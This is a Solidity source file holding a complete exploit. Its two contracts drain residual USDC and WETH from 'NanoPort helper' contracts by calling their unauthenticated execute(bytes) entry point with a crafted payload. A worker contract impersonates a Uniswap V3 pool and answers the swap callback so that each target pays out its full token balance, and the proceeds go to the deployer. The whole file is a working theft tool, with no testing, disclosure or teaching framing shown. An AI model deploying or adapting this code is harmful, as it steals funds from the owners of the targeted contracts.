// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20D {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

/// @notice Atomically drains NanoPort helper residual ERC20 balances via its
/// unauthenticated execute(bytes) callback surface.
/// The outer contract is created in a single transaction; its constructor
/// deploys the worker (which has runtime code) and invokes drainAll, so the
/// worker can receive the target's swap callback within the same transaction.
contract NanoPortDrainer {
    event Drained(address indexed beneficiary, uint256 usdcAmount, uint256 wethAmount);

    constructor(address[] memory targets, address usdc, address weth) {
        NanoPortWorker worker = new NanoPortWorker(usdc, weth);
        (uint256 bu, uint256 bw) = worker.drainAll(targets, msg.sender);
        emit Drained(msg.sender, bu, bw);
    }
}

contract NanoPortWorker {
    address public immutable usdc;
    address public immutable weth;
    address public activeTarget;
    uint8 public mode; // 0 = drain USDC, 1 = drain WETH

    constructor(address usdc_, address weth_) {
        usdc = usdc_;
        weth = weth_;
    }

    function token0() external view returns (address) { return usdc; }
    function token1() external view returns (address) { return weth; }

    function drainAll(address[] memory targets, address beneficiary) external returns (uint256 bu, uint256 bw) {
        for (uint256 i = 0; i < targets.length; i++) {
            if (targets[i] != address(0)) _drain(targets[i]);
        }
        bu = IERC20D(usdc).balanceOf(address(this));
        if (bu > 0) require(IERC20D(usdc).transfer(beneficiary, bu), "usdc transfer");
        bw = IERC20D(weth).balanceOf(address(this));
        if (bw > 0) require(IERC20D(weth).transfer(beneficiary, bw), "weth transfer");
    }

    function _drain(address target) internal {
        activeTarget = target;
        mode = 0;
        bytes memory header = new bytes(74);
        header[0] = 0x01;
        header[1] = 0x02;
        for (uint256 i = 2; i < 10; i++) header[i] = 0xff;
        bytes memory ins = abi.encodePacked(uint8(0), uint8(0), address(this), uint256(0), bytes32(0));
        bytes memory payload = bytes.concat(header, ins, ins);
        (bool ok, bytes memory ret) = target.call(abi.encodeWithSelector(bytes4(0x09c5eabe), payload));
        if (!ok) {
            assembly { revert(add(ret, 0x20), mload(ret)) }
        }
        activeTarget = address(0);
    }

    /// @dev Uniswap V3 pool swap() signature called by NanoPort execute().
    function swap(address, bool, int256, uint160, bytes calldata data) external returns (int256, int256) {
        require(msg.sender == activeTarget, "only active target");
        int256 a0;
        int256 a1;
        if (mode == 0) {
            a0 = int256(IERC20D(usdc).balanceOf(activeTarget));
            a1 = 0;
            mode = 1;
        } else {
            a0 = 0;
            a1 = int256(IERC20D(weth).balanceOf(activeTarget));
            mode = 2;
        }
        (bool ok, bytes memory ret) = activeTarget.call(abi.encodeWithSelector(bytes4(0xfa461e33), a0, a1, data));
        if (!ok) {
            assembly { revert(add(ret, 0x20), mload(ret)) }
        }
        return (0, 0);
    }
}
